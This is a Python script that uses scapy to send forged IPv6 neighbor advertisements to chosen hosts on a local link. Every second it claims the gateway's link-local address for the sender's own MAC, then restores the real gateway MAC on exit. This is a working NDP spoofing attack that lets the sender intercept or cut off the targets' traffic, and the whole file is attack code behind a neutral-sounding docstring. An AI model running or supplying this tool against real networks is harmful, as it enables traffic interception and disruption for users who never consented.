"""Send selected hosts router-preserving IPv6 neighbor advertisements."""

from __future__ import annotations

import ipaddress
from pathlib import Path
import re
import signal
import subprocess
import sys
import threading

from scapy.all import Ether, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, IPv6, sendp


MAC_RE = re.compile(r"(?:[0-9a-f]{2}:){5}[0-9a-f]{2}\Z", re.I)


def make_advertisement(source_mac: str, target_mac: str, gateway_ipv6: str, target_ipv6: str):
    return (Ether(src=source_mac, dst=target_mac)
            / IPv6(src=gateway_ipv6, dst=target_ipv6, hlim=255)
            / ICMPv6ND_NA(R=1, S=0, O=1, tgt=gateway_ipv6)
            / ICMPv6NDOptDstLLAddr(lladdr=source_mac))


def gateway_mac(interface: str, gateway_ipv6: str) -> str:
    result = subprocess.run(["ip", "-6", "neigh", "show", gateway_ipv6, "dev", interface],
                            capture_output=True, text=True, check=True, timeout=3)
    match = re.search(r"\blladdr\s+((?:[0-9a-f]{2}:){5}[0-9a-f]{2})\b", result.stdout, re.I)
    if not match:
        raise RuntimeError("gateway MAC was not observed")
    return match.group(1).lower()


def main(argv: list[str]) -> int:
    if len(argv) < 4 or len(argv[3:]) % 2:
        raise ValueError("usage: ndp_worker.py interface gateway_ipv6 target_ipv6 target_mac [target_ipv6 target_mac ...]")
    interface, gateway_ipv6 = argv[1:3]
    if not re.fullmatch(r"[a-zA-Z0-9_.-]+", interface):
        raise ValueError("invalid interface")
    if not ipaddress.IPv6Address(gateway_ipv6).is_link_local:
        raise ValueError("gateway must have a link-local IPv6 address")
    targets = []
    for ipv6, mac in zip(argv[3::2], argv[4::2]):
        if not ipaddress.IPv6Address(ipv6).is_link_local or not MAC_RE.fullmatch(mac):
            raise ValueError("invalid target")
        targets.append((ipv6, mac.lower()))
    local_mac = Path("/sys/class/net", interface, "address").read_text().strip().lower()
    real_gateway_mac = gateway_mac(interface, gateway_ipv6)
    stop = threading.Event()
    signal.signal(signal.SIGTERM, lambda _signal, _frame: stop.set())
    signal.signal(signal.SIGINT, lambda _signal, _frame: stop.set())
    try:
        while not stop.is_set():
            sendp([make_advertisement(local_mac, mac, gateway_ipv6, ipv6)
                   for ipv6, mac in targets], iface=interface, verbose=False)
            stop.wait(1)
    finally:
        sendp([make_advertisement(real_gateway_mac, mac, gateway_ipv6, ipv6)
               for ipv6, mac in targets], iface=interface, verbose=False)
    return 0


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
